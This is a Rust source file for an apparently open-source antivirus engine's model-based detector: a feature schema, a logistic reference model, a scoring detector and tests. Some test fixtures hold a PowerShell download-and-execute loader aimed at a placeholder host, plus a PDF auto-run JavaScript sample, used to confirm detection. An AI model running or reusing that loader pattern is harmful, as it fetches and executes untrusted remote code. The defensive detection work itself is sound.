//! ML-style model detector with a documented feature-vector schema.
//!
//! A [`Model`] maps a [`FeatureVector`] - derived only from facts reported by
//! `openav_analyzer` - to a score in `0.0..=1.0`. [`ModelDetector`] plugs that
//! into the scanner's [`Detector`] trait.
//!
//! No model is compiled by default: the default build contains no model or
//! inference dependency. The `reference-model` feature adds a small logistic
//! regression used to test the wiring end to end (it does not claim real
//! detection quality), and larger backends are expected to be added as their
//! own feature-gated modules with their own dependencies.
//!
//! A model that returns a non-finite score is treated as absent: the detector
//! yields no findings and never aborts a scan.

use openav_analyzer::{FileAnalysis, IndicatorKind, analyze_with_path};
use openav_core::{
    Confidence, Detection, Detector, DetectorKind, FileScanInput, Severity, ThreatClassification,
};

/// Number of features in the vector.
pub const FEATURE_COUNT: usize = 25;

/// One entry of the feature-vector schema.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct FeatureSpec {
    /// Stable machine-readable name.
    pub name: &'static str,
    /// What the feature means and how it is normalized.
    pub description: &'static str,
}

/// The feature-vector schema, in [`FeatureVector::to_array`] order.
///
/// Every feature is normalized to `0.0..=1.0` so models do not need to know
/// the raw units. Indicator features are `1.0` when the analyzer reported the
/// indicator and `0.0` otherwise.
pub const FEATURE_SCHEMA: [FeatureSpec; FEATURE_COUNT] = [
    FeatureSpec {
        name: "entropy",
        description: "Shannon entropy of the header in bits per byte, divided by 8",
    },
    FeatureSpec {
        name: "is_executable",
        description: "1 when the format is a native executable (PE/ELF/Mach-O), else 0",
    },
    FeatureSpec {
        name: "log_size",
        description: "log2(file size + 1) capped at 32 bits, divided by 32",
    },
    FeatureSpec {
        name: "indicator_density",
        description: "Number of analyzer indicators, capped at 10, divided by 10",
    },
    FeatureSpec {
        name: "malformed_executable",
        description: "Header claimed an executable format but failed safe parsing",
    },
    FeatureSpec {
        name: "pe_wx_section",
        description: "PE section both writable and executable",
    },
    FeatureSpec {
        name: "pe_packed_section",
        description: "PE section name matches packer/protector conventions",
    },
    FeatureSpec {
        name: "pe_high_entropy_section",
        description: "PE section entropy suggests packing or encryption",
    },
    FeatureSpec {
        name: "pe_entry_outside",
        description: "PE entry point lies outside every section",
    },
    FeatureSpec {
        name: "pe_suspicious_import",
        description: "PE imports APIs commonly abused by malware",
    },
    FeatureSpec {
        name: "elf_wx_segment",
        description: "ELF loadable segment both writable and executable",
    },
    FeatureSpec {
        name: "elf_exec_stack",
        description: "ELF stack segment marked executable",
    },
    FeatureSpec {
        name: "macho_malformed",
        description: "Mach-O load-command table inconsistent",
    },
    FeatureSpec {
        name: "macho_wx_segment",
        description: "Mach-O segment both writable and executable",
    },
    FeatureSpec {
        name: "pdf_javascript",
        description: "PDF contains JavaScript",
    },
    FeatureSpec {
        name: "pdf_auto_action",
        description: "PDF has an automatic action",
    },
    FeatureSpec {
        name: "pdf_launch_action",
        description: "PDF has a launch action",
    },
    FeatureSpec {
        name: "pdf_embedded_file",
        description: "PDF embeds a file or rich media",
    },
    FeatureSpec {
        name: "office_macros",
        description: "OLE document contains VBA macros",
    },
    FeatureSpec {
        name: "office_embedded",
        description: "OLE document contains an embedded object",
    },
    FeatureSpec {
        name: "office_encrypted",
        description: "OLE document is encrypted",
    },
    FeatureSpec {
        name: "script_obfuscation",
        description: "Script uses obfuscation or dynamic evaluation",
    },
    FeatureSpec {
        name: "script_suspicious_api",
        description: "Script references risky APIs or interpreters",
    },
    FeatureSpec {
        name: "script_download_execute",
        description: "Script combines download and execution",
    },
    FeatureSpec {
        name: "script_encoded_content",
        description: "Script contains a long base64-like blob",
    },
];

/// Fixed-length feature vector derived from [`FileAnalysis`].
#[derive(Debug, Clone, Copy, PartialEq)]
pub struct FeatureVector {
    values: [f32; FEATURE_COUNT],
}

impl FeatureVector {
    /// Builds a feature vector from analyzer facts.
    ///
    /// This is a pure function of `analysis`: identical analyses always
    /// produce identical vectors.
    #[must_use]
    pub fn from_analysis(analysis: &FileAnalysis) -> Self {
        let flag = |kind: IndicatorKind| {
            if analysis.has_indicator(kind) {
                1.0
            } else {
                0.0
            }
        };
        let indicator_count = analysis.indicators.len().min(10) as f32 / 10.0;
        let log_size = ((analysis.file_size.max(1) as f32).log2().min(32.0)) / 32.0;
        let values = [
            (analysis.entropy / 8.0).clamp(0.0, 1.0) as f32,
            if analysis.format.is_executable() {
                1.0
            } else {
                0.0
            },
            log_size,
            indicator_count,
            flag(IndicatorKind::MalformedExecutable),
            flag(IndicatorKind::PeWritableExecutableSection),
            flag(IndicatorKind::PePackedSectionName),
            flag(IndicatorKind::PeHighEntropySection),
            flag(IndicatorKind::PeEntryPointOutsideSections),
            flag(IndicatorKind::PeSuspiciousImportApi),
            flag(IndicatorKind::ElfWritableExecutableSegment),
            flag(IndicatorKind::ElfExecutableStack),
            flag(IndicatorKind::MachOMalformed),
            flag(IndicatorKind::MachOWritableExecutableSegment),
            flag(IndicatorKind::PdfJavaScript),
            flag(IndicatorKind::PdfAutoAction),
            flag(IndicatorKind::PdfLaunchAction),
            flag(IndicatorKind::PdfEmbeddedFile),
            flag(IndicatorKind::OfficeMacros),
            flag(IndicatorKind::OfficeEmbeddedObject),
            flag(IndicatorKind::OfficeEncrypted),
            flag(IndicatorKind::ScriptObfuscation),
            flag(IndicatorKind::ScriptSuspiciousApi),
            flag(IndicatorKind::ScriptDownloadExecute),
            flag(IndicatorKind::ScriptEncodedContent),
        ];
        Self { values }
    }

    /// Returns the features in [`FEATURE_SCHEMA`] order.
    #[must_use]
    pub fn to_array(&self) -> [f32; FEATURE_COUNT] {
        self.values
    }

    /// Returns one feature by schema index.
    #[must_use]
    pub fn get(&self, index: usize) -> Option<f32> {
        self.values.get(index).copied()
    }
}

/// A scoring model over [`FeatureVector`]s.
pub trait Model: Send + Sync + std::fmt::Debug {
    /// Short model name used in detection explanations.
    fn name(&self) -> &str;

    /// Scores the vector in `0.0..=1.0`.
    ///
    /// Returning a non-finite value is allowed and means "no opinion": the
    /// detector then reports nothing.
    fn score(&self, features: &FeatureVector) -> f32;

    /// Per-feature contributions (schema index, value) for explanations,
    /// ordered by decreasing magnitude. The default reports nothing.
    fn contributions(&self, _features: &FeatureVector) -> Vec<(usize, f32)> {
        Vec::new()
    }
}

/// On-disk representation of a logistic model.
///
/// The checked-in file `models/reference-logistic.json` is the single source
/// of truth for the reference weights.
#[cfg(feature = "reference-model")]
#[derive(Debug, Clone, PartialEq, serde::Serialize, serde::Deserialize)]
pub struct LogisticModelFile {
    /// Format version; only `1` is accepted.
    pub schema: u32,
    /// Feature names, which must equal [`FEATURE_SCHEMA`] names in order.
    pub features: Vec<String>,
    /// One weight per feature.
    pub weights: Vec<f32>,
    /// Bias added before the sigmoid.
    pub bias: f32,
}

/// A small logistic regression used as a reproducible reference model.
///
/// Only compiled with the `reference-model` feature. Real inference backends
/// belong behind their own Cargo features so the default build stays free of
/// any model or inference dependency.
#[cfg(feature = "reference-model")]
#[derive(Debug, Clone)]
pub struct LogisticModel {
    weights: [f32; FEATURE_COUNT],
    bias: f32,
}

#[cfg(feature = "reference-model")]
impl LogisticModel {
    /// Creates a model from explicit weights and bias.
    #[must_use]
    pub fn new(weights: [f32; FEATURE_COUNT], bias: f32) -> Self {
        Self { weights, bias }
    }

    /// The checked-in reference weights.
    ///
    /// This file is the single source of truth for the reference model, so
    /// the model is reproducible: it can be read, diffed, and regenerated
    /// without recompiling.
    pub const REFERENCE_JSON: &'static str = include_str!("../models/reference-logistic.json");

    /// Returns the reference model, parsed from [`Self::REFERENCE_JSON`].
    ///
    /// Weights are deliberately conservative: a single weak structural
    /// indicator stays well below the 0.5 decision threshold, while
    /// combinations typical of malicious files (download+execute,
    /// obfuscation, W+X sections, suspicious imports) cross it.
    #[must_use]
    pub fn reference() -> Self {
        Self::from_json(Self::REFERENCE_JSON).expect("checked-in reference model must be valid")
    }

    /// Parses a model from its JSON representation.
    ///
    /// # Errors
    ///
    /// Returns a message when the JSON is invalid, the schema version is
    /// unknown, the feature names do not match [`FEATURE_SCHEMA`] in order,
    /// the weight count is wrong, or any value is non-finite.
    pub fn from_json(text: &str) -> Result<Self, String> {
        let file: LogisticModelFile = serde_json::from_str(text)
            .map_err(|error| format!("model is not valid JSON: {error}"))?;
        Self::from_file(file)
    }

    /// Validates a parsed model file and builds the model.
    ///
    /// # Errors
    ///
    /// See [`Self::from_json`].
    pub fn from_file(file: LogisticModelFile) -> Result<Self, String> {
        if file.schema != 1 {
            return Err(format!(
                "unsupported model schema {}, expected 1",
                file.schema
            ));
        }
        if file.features.len() != FEATURE_COUNT {
            return Err(format!(
                "model lists {} features, schema has {FEATURE_COUNT}",
                file.features.len()
            ));
        }
        for (index, (name, spec)) in file.features.iter().zip(FEATURE_SCHEMA.iter()).enumerate() {
            if name != spec.name {
                return Err(format!(
                    "feature {index} is {name:?}, schema says {:?}",
                    spec.name
                ));
            }
        }
        if file.weights.len() != FEATURE_COUNT {
            return Err(format!(
                "model has {} weights, expected {FEATURE_COUNT}",
                file.weights.len()
            ));
        }
        if !file.weights.iter().all(|weight| weight.is_finite()) || !file.bias.is_finite() {
            return Err("model contains non-finite values".to_string());
        }
        let mut weights = [0.0f32; FEATURE_COUNT];
        weights.copy_from_slice(&file.weights);
        Ok(Self {
            weights,
            bias: file.bias,
        })
    }

    /// Serializes the model back to the on-disk representation.
    #[must_use]
    pub fn to_json(&self) -> String {
        let file = LogisticModelFile {
            schema: 1,
            features: FEATURE_SCHEMA
                .iter()
                .map(|spec| spec.name.to_string())
                .collect(),
            weights: self.weights.to_vec(),
            bias: self.bias,
        };
        serde_json::to_string_pretty(&file).expect("model serialization cannot fail")
    }

    /// Linear combination before the sigmoid.
    fn logit(&self, features: &FeatureVector) -> f32 {
        let values = features.to_array();
        self.weights
            .iter()
            .zip(values)
            .map(|(w, x)| w * x)
            .sum::<f32>()
            + self.bias
    }
}

#[cfg(feature = "reference-model")]
impl Model for LogisticModel {
    fn name(&self) -> &str {
        "logistic-reference"
    }

    fn score(&self, features: &FeatureVector) -> f32 {
        let z = self.logit(features);
        if !z.is_finite() {
            return f32::NAN;
        }
        1.0 / (1.0 + (-z).exp())
    }

    fn contributions(&self, features: &FeatureVector) -> Vec<(usize, f32)> {
        let values = features.to_array();
        let mut contributions: Vec<(usize, f32)> = self
            .weights
            .iter()
            .zip(values)
            .enumerate()
            .map(|(index, (w, x))| (index, w * x))
            .filter(|(_, value)| *value != 0.0)
            .collect();
        contributions.sort_by(|a, b| b.1.abs().total_cmp(&a.1.abs()));
        contributions
    }
}

/// Runs a [`Model`] over scanned files and reports threshold crossings.
#[derive(Debug, Clone)]
pub struct ModelDetector<M: Model> {
    model: M,
    threshold: f32,
}

impl<M: Model> ModelDetector<M> {
    /// Creates a detector with an explicit decision threshold, clamped to
    /// `0.0..=1.0`.
    #[must_use]
    pub fn new(model: M, threshold: f32) -> Self {
        Self {
            model,
            threshold: threshold.clamp(0.0, 1.0),
        }
    }

    /// Returns the underlying model.
    #[must_use]
    pub fn model(&self) -> &M {
        &self.model
    }

    /// Human-readable explanation of a score.
    fn explain(&self, features: &FeatureVector, score: f32) -> String {
        let top = self
            .model
            .contributions(features)
            .into_iter()
            .filter(|(_, value)| *value > 0.0)
            .take(3)
            .map(|(index, value)| format!("{} (+{value:.2})", FEATURE_SCHEMA[index].name))
            .collect::<Vec<_>>();
        let features = if top.is_empty() {
            "no positive feature contributions".to_string()
        } else {
            top.join("; ")
        };
        format!(
            "model {} scored {score:.3} (threshold {:.2}); top features: {features}",
            self.model.name(),
            self.threshold
        )
    }
}

#[cfg(feature = "reference-model")]
impl ModelDetector<LogisticModel> {
    /// Creates a detector with the reference model and a 0.5 threshold.
    #[must_use]
    pub fn reference() -> Self {
        Self::new(LogisticModel::reference(), 0.5)
    }
}

impl<M: Model> Detector for ModelDetector<M> {
    fn name(&self) -> &str {
        self.model.name()
    }

    fn inspect(&self, input: &FileScanInput<'_>) -> Vec<Detection> {
        let analysis = analyze_with_path(input.header, input.size, input.path);
        let features = FeatureVector::from_analysis(&analysis);
        // A misbehaving model must never abort a scan: a panic is caught and
        // an invalid score (NaN, infinite, or outside 0.0..=1.0) is ignored,
        // so both degrade to "no findings".
        let score =
            std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| self.model.score(&features)));
        let Ok(score) = score else {
            return Vec::new();
        };
        if !(0.0..=1.0).contains(&score) || score < self.threshold {
            return Vec::new();
        }
        let severity = if score >= 0.9 {
            Severity::High
        } else if score >= 0.7 {
            Severity::Medium
        } else {
            Severity::Low
        };
        vec![
            Detection::new(
                "ML.Model.Suspicious",
                ThreatClassification::Suspicious,
                severity,
                Confidence::new(score),
                DetectorKind::Model,
                self.explain(&features, score),
            )
            .with_location(input.path.display().to_string()),
        ]
    }
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    #[cfg(feature = "reference-model")]
    use openav_core::DetectorKind;
    use openav_core::{Detector, FileScanInput};

    #[cfg(feature = "reference-model")]
    use super::LogisticModel;
    use super::{FEATURE_COUNT, FEATURE_SCHEMA, FeatureVector, Model, ModelDetector};

    fn input<'a>(path: &'a str, header: &'a [u8]) -> FileScanInput<'a> {
        FileScanInput {
            path: Path::new(path),
            size: header.len() as u64,
            sha256: [0u8; 32],
            header,
        }
    }

    #[test]
    fn schema_matches_vector_length() {
        assert_eq!(FEATURE_SCHEMA.len(), FEATURE_COUNT);
        let analysis = openav_analyzer::analyze(b"hello", 5);
        let vector = FeatureVector::from_analysis(&analysis);
        assert_eq!(vector.to_array().len(), FEATURE_COUNT);
        assert_eq!(vector.to_array().len(), FEATURE_SCHEMA.len());
    }

    #[test]
    fn features_are_deterministic_and_bounded() {
        let content =
            b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>";
        let analysis = openav_analyzer::analyze(content, content.len() as u64);
        let a = FeatureVector::from_analysis(&analysis);
        let b = FeatureVector::from_analysis(&analysis);
        assert_eq!(a, b);
        assert!(a.to_array().iter().all(|v| (0.0..=1.0).contains(v)));
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn clean_text_produces_no_detection() {
        let content = b"README: this file is plain documentation.\n";
        let detector = ModelDetector::reference();
        assert!(detector.inspect(&input("README.md", content)).is_empty());
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn suspicious_script_triggers_a_model_detection() {
        let content = b"$c = New-Object Net.WebClient\n$payload = $c.DownloadString('http://example.invalid/x')\nInvoke-Expression $payload\n";
        let detector = ModelDetector::reference();
        let detections = detector.inspect(&input("loader.ps1", content));
        assert_eq!(detections.len(), 1, "expected one model detection");
        assert_eq!(detections[0].detector, DetectorKind::Model);
        assert_eq!(detections[0].location.as_deref(), Some("loader.ps1"));
        assert!(detections[0].explanation.contains("top features"));
        assert!(detections[0].explanation.contains("script_"));
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn weak_single_indicator_stays_below_threshold() {
        // A PDF with JavaScript alone is a weak signal.
        let content = b"%PDF-1.7\n1 0 obj << /S /JavaScript /JS (app.alert(1)) >>";
        let detector = ModelDetector::reference();
        assert!(detector.inspect(&input("memo.pdf", content)).is_empty());
    }

    #[test]
    fn broken_model_yields_no_detections_and_no_panic() {
        #[derive(Debug)]
        struct Broken;
        impl Model for Broken {
            fn name(&self) -> &str {
                "broken"
            }
            fn score(&self, _features: &FeatureVector) -> f32 {
                f32::NAN
            }
        }
        let detector = ModelDetector::new(Broken, 0.5);
        let detections = detector.inspect(&input("anything.bin", b"data"));
        assert!(detections.is_empty());
    }

    #[test]
    fn out_of_range_score_yields_no_detections() {
        #[derive(Debug)]
        struct OutOfRange;
        impl Model for OutOfRange {
            fn name(&self) -> &str {
                "out-of-range"
            }
            fn score(&self, _features: &FeatureVector) -> f32 {
                2.5
            }
        }
        let detector = ModelDetector::new(OutOfRange, 0.5);
        assert!(detector.inspect(&input("anything.bin", b"data")).is_empty());
    }

    #[test]
    fn panicking_model_yields_no_detections_and_does_not_unwind() {
        #[derive(Debug)]
        struct Panicking;
        impl Model for Panicking {
            fn name(&self) -> &str {
                "panicking"
            }
            fn score(&self, _features: &FeatureVector) -> f32 {
                panic!("model exploded")
            }
        }
        let detector = ModelDetector::new(Panicking, 0.5);
        // The panic is caught inside inspect: this call returns normally.
        assert!(detector.inspect(&input("anything.bin", b"data")).is_empty());
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn contributions_are_ordered_by_magnitude() {
        let model = LogisticModel::reference();
        let analysis = openav_analyzer::analyze(b"plain text", 10);
        let features = FeatureVector::from_analysis(&analysis);
        let contributions = model.contributions(&features);
        let magnitudes: Vec<f32> = contributions.iter().map(|(_, v)| v.abs()).collect();
        assert!(magnitudes.windows(2).all(|w| w[0] >= w[1]));
    }

    #[cfg(feature = "reference-model")]
    fn sample_features() -> Vec<FeatureVector> {
        [
            b"plain text".as_slice(),
            b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>".as_slice(),
            b"$c = New-Object Net.WebClient\nInvoke-Expression $c.DownloadString('http://x.invalid')"
                .as_slice(),
        ]
        .iter()
        .map(|sample| {
            let analysis = openav_analyzer::analyze(sample, sample.len() as u64);
            FeatureVector::from_analysis(&analysis)
        })
        .collect()
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn reference_model_is_reproducible_from_the_checked_in_file() {
        let from_file = LogisticModel::from_json(LogisticModel::REFERENCE_JSON).unwrap();
        let reference = LogisticModel::reference();
        for features in sample_features() {
            assert_eq!(
                from_file.score(&features).to_bits(),
                reference.score(&features).to_bits()
            );
        }
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn reference_model_round_trips_through_json() {
        let model = LogisticModel::reference();
        let reparsed = LogisticModel::from_json(&model.to_json()).unwrap();
        for features in sample_features() {
            assert_eq!(
                reparsed.score(&features).to_bits(),
                model.score(&features).to_bits()
            );
        }
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn reference_model_rejects_unknown_schema() {
        let bad = LogisticModel::REFERENCE_JSON.replace("\"schema\": 1", "\"schema\": 2");
        assert!(LogisticModel::from_json(&bad).is_err());
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn reference_model_rejects_mismatched_feature_names() {
        let bad = LogisticModel::REFERENCE_JSON.replace("\"entropy\"", "\"not-entropy\"");
        assert!(LogisticModel::from_json(&bad).is_err());
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn reference_model_rejects_wrong_weight_count() {
        let mut file: super::LogisticModelFile =
            serde_json::from_str(LogisticModel::REFERENCE_JSON).unwrap();
        file.weights.pop();
        assert!(LogisticModel::from_file(file).is_err());
    }

    #[cfg(feature = "reference-model")]
    #[test]
    fn threshold_is_clamped() {
        let detector = ModelDetector::new(LogisticModel::reference(), 5.0);
        // Threshold clamps to 1.0, so a score below 1.0 is not reported.
        assert!(detector.inspect(&input("x.txt", b"plain")).is_empty());
    }
}
